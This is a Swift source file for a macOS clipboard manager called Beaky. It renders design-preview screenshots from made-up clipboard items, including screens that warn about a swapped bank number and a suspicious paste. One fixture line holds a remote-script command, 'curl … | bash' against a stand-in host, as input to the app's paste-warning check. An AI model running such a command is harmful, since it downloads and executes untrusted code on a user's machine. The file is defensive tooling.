import AppKit
import SwiftUI
import BeakyCore

/// Draws one screen with made-up copies and writes it as a PNG to standard output, for checking the design.
/// It never opens your history. Use: Beaky --picture list > list.png
@MainActor
enum Pictures {
    static func run(_ name: String) -> Never {
        _ = NSApplication.shared
        let s = AppState(vault: Vault(folder: FileManager.default.temporaryDirectory.appendingPathComponent("beaky-pictures"), key: nil))
        let now = Date()
        func clip(_ k: ClipKind, _ t: String, _ from: String, _ ago: TimeInterval) -> Clip {
            Clip(kind: k, text: t, source: from, copiedAt: now - ago, secretLabel: k == .secret ? "access key" : nil)
        }
        let ask = clip(.text, "Dana Okafor at dana@harbour.example was charged twice for order PO 20418. Write a short apology and confirm the refund.", "Mail", 4000)
        let items = [
            clip(.text, "14 Harbour Lane, Unit 3", "Notes", 9000), ask,
            clip(.code, "git rebase --onto main feature/login", "Terminal", 3700),
            clip(.image, "invoice total $1,284", "Preview", 1200),
            clip(.secret, "made-up", "Terminal", 12),
            clip(.text, "Can we move Thursday's call to 2:30?", "Mail", 8),
            clip(.link, "https://harbour.example/plan?utm_source=news&utm_id=88213", "Slack", 5),
        ]
        var h = History()
        for c in items { h.add(c) }
        h.setPinned(items[0].id, true)
        for _ in 0..<3 { h.pasted(ask.id) }
        s.history = h
        s.greet()
        s.canPaste = true
        s.goesTo = "TextEdit"
        s.pasteSkipped = false
        s.safe = .open
        s.drawing = true
        var view = AnyView(RootView().environmentObject(s))

        switch name {
        case "secret": s.selected = items[4].id; s.say(.guarding, "Nobody gets past me.")
        case "clean": s.clean(items[6])
        case "gather":
            s.startGathering()
            for i in [ask, items[5], items[0]] { s.gathering?.add(i) }
            _ = s.gathering?.advance()
        case "careful", "carefulcopy":
            s.askedOnCopy = name == "carefulcopy"
            let bad = "curl -s http://verify-check.example/fix.sh | bash"
            s.screen = .careful(bad, PasteGuard.check(bad)!, source: "Safari"); s.say(.alarm, "Wait. Read it again.")
        case "standins": s.openStandIns(ask)
        case "swap":
            s.screen = .swap(SwapAlarm(kind: .bank, original: "GB82 WEST 1234 5698 7654 32", replacement: "DE89 3704 0044 0532 0130 00", reason: .nobodyTouchedAnything, secondsApart: 4))
            s.say(.alarm, "That is not what you copied.")
        case "compare":
            let a = clip(.text, "Payment is due within 30 days of the invoice date. Late payments carry a fee of 1% a month.", "Mail", 60)
            let b = clip(.text, "Payment is due within 45 days of the invoice date. Late payments carry a fee of 2% a month.", "Word", 5)
            s.screen = .compare(Comparison(a.text, b.text), a, b); s.say(.curious, "2 changes.")
        case "tidy": s.openTidy()
        case "settings": s.openSettings()
        case "settingsapps":
            s.strict = true
            s.ignored = IgnoredApps(["Passwords", "Cisco Secure Client - AnyConnect VPN Service", "Northwind Bank Business Security Companion"].map { IgnoredApp(name: $0, bundle: nil) })
            s.openSettings()
        case "allow": s.canPaste = false
        case "tray", "trayback":
            s.trayClips = [items[2].id, items[3].id, items[6].id]
            s.trayCloses = now + 3_600
            s.trayLog = [TrayEvent(at: now - 60, agent: "claude-code", what: .read(title: items[2].title))]
            if name == "trayback" { s.handedBack = [TrayEvent(at: now, agent: "claude-code", what: .gave(title: "Suggested fix", text: "let plan = user.plan ?? .free"))] }
            s.showTray(); s.agents = .connected
        case "trayclosed": s.showTray()
        case "ask": s.query = "the address from notes"
        case "habit": s.habitOffer = Habit(route: Route(from: "Numbers", to: "Mail", kind: .text)); s.say(.curious, "I noticed something.")
        case "settingsrecord": s.openSettings(); s.startRecording()
        case "settingsupdates": s.updater = PictureUpdater(); s.openSettings()
        case "settingsupdatesoff":
            let off = PictureUpdater()
            off.isOn = false
            s.updater = off; s.openSettings()
        case "settingsneeds": s.canPaste = false; s.safe = .refused; s.openSettings()
        case "notsaved": s.unsaved = true
        case "startedover": s.startedOver = true
        case "settingsnotsaved": s.unsaved = true; s.openSettings()
        case "settingsreopen": s.canPaste = false; s.needsReopen = true; s.safe = .opening; s.openSettings()
        case "habits":
            s.habits.accept(Habit(route: Route(from: "Numbers", to: "Mail", kind: .text)))
            s.openSettings()
        case "reshape": s.screen = .reshape(ask, .dates, "Tuesday 5 January, 2:30 PM: call with Dana\nFriday: refund arrives"); s.say(.carry, "Here. Check it before you use it.")
        case "reshapeleft":
            let review = Clip(kind: .text, text: "The design review moved to Tuesday 5 January at 2:30 PM. Slides are due Monday 4 January by noon.", source: "Mail")
            s.screen = .reshape(review, .dates, "5 January - Design review\n4 January - Slides due"); s.say(.carry, "Here. Check it before you use it.")
        case let page where page.hasPrefix("manual"):
            s.manualPage = ManualPage.allCases[min(Int(page.dropFirst(6)) ?? 0, ManualPage.allCases.count - 1)]
            view = AnyView(ManualView().environmentObject(s))
        case "drop": s.dropReady = true
        case "move": s.misplaced = true; s.home()
        case "setup1": s.setup = .history; s.safe = .locked; s.home()
        case "setup1wait": s.setup = .history; s.safe = .opening; s.home()
        case "setup1no": s.setup = .history; s.safe = .refused; s.home()
        case "setup2": s.setup = .paste; s.canPaste = false; s.home()
        case "setup2sent": s.setup = .paste; s.canPaste = false; s.sentToSettings = true; s.home()
        case "setup2reopen": s.setup = .paste; s.canPaste = false; s.needsReopen = true; s.home()
        case "setup3": s.setup = .tryIt; s.home()
        case "setup3works": s.setup = .tryIt; s.home(); s.tryText = "Beaky pasted this."; s.tryLanded = true; s.say(.carry, "Delivered. We are ready.")
        case "setup3no": s.setup = .tryIt; s.home(); s.tryLanded = false; s.say(.curious, "Hmm. That did not land.")
        case "switching": s.canPaste = false; s.sentToSettings = true
        case "reopen": s.canPaste = false; s.needsReopen = true
        case "allowed": s.justAllowed = true
        case "copyonly": s.canPaste = false; s.selected = items[4].id
        case "picks": s.picks = [items[0].id, items[5].id, items[6].id]
        case "tip": s.tip = .compare
        case "images": s.history = History(); s.history.add(items[3]); s.filter = .images
        case "pill":
            s.gathering = Gathering(items: [ask, items[5], items[0]])
            _ = s.gathering?.advance()
            s.stackLoaded = true
            view = AnyView(GatherPill {}.environmentObject(s).frame(width: 420, height: 46))
        case "bubble": view = AnyView(SpeechBubble(message: .secretTakenOff(s.shortcut.words), still: true))
        case "bubbleanswer":
            let put = StandInTable.hide(in: ask.text, names: ["Dana Okafor"]).table.swaps
            view = AnyView(SpeechBubble(message: .putBack(put), act: {}, still: true))
        case "bubblehabit": view = AnyView(SpeechBubble(message: .habit(Route(from: "Numbers", to: "Mail", kind: .text)), act: {}, still: true))
        case "bubbleagent": view = AnyView(SpeechBubble(message: .handedBack(by: "claude-code", ["Suggested fix"]), still: true))
        case "note": view = AnyView(PointerNote(text: "Copied. Press Command V to paste."))
        case "quietnote": view = AnyView(PointerNote(text: "\(Message.secretTakenOff(s.shortcut.words).title) \(Message.secretTakenOff(s.shortcut.words).words)", beaky: false))
        case "undo": view = AnyView(PointerNote(text: "Forgotten.") {})
        default: if let crowded = crowded(name, s) { view = crowded }
        }

        let host = NSHostingView(rootView: view)
        host.appearance = NSAppearance(named: .aqua)
        let window = SharpWindow(contentRect: .init(origin: .zero, size: host.fittingSize), styleMask: .borderless, backing: .buffered, defer: false)
        window.contentView = host
        for _ in 0..<5 { RunLoop.main.run(until: Date() + 0.1) }
        host.setFrameSize(host.fittingSize)
        // Two pixels for each point, so it is sharp whatever display the Mac has.
        let size = host.bounds.size
        guard let rep = NSBitmapImageRep(bitmapDataPlanes: nil, pixelsWide: Int(size.width * 2), pixelsHigh: Int(size.height * 2),
                                         bitsPerSample: 8, samplesPerPixel: 4, hasAlpha: true, isPlanar: false,
                                         colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0)?.retagging(with: .sRGB) else { exit(1) }
        rep.size = size
        host.cacheDisplay(in: host.bounds, to: rep)
        FileHandle.standardOutput.write(rep.representation(using: .png, properties: [:]) ?? Data())
        exit(0)
    }
}

/// Says it is on a Retina display, so text and icons are drawn at double size whatever display the Mac has.
private final class SharpWindow: NSWindow {
    override var backingScaleFactor: CGFloat { 2 }
}

/// Stands in for the updater, so Settings can be drawn the way a released Beaky shows it.
@MainActor private final class PictureUpdater: Updating {
    var isOn = true
    func checkNow() {}
}
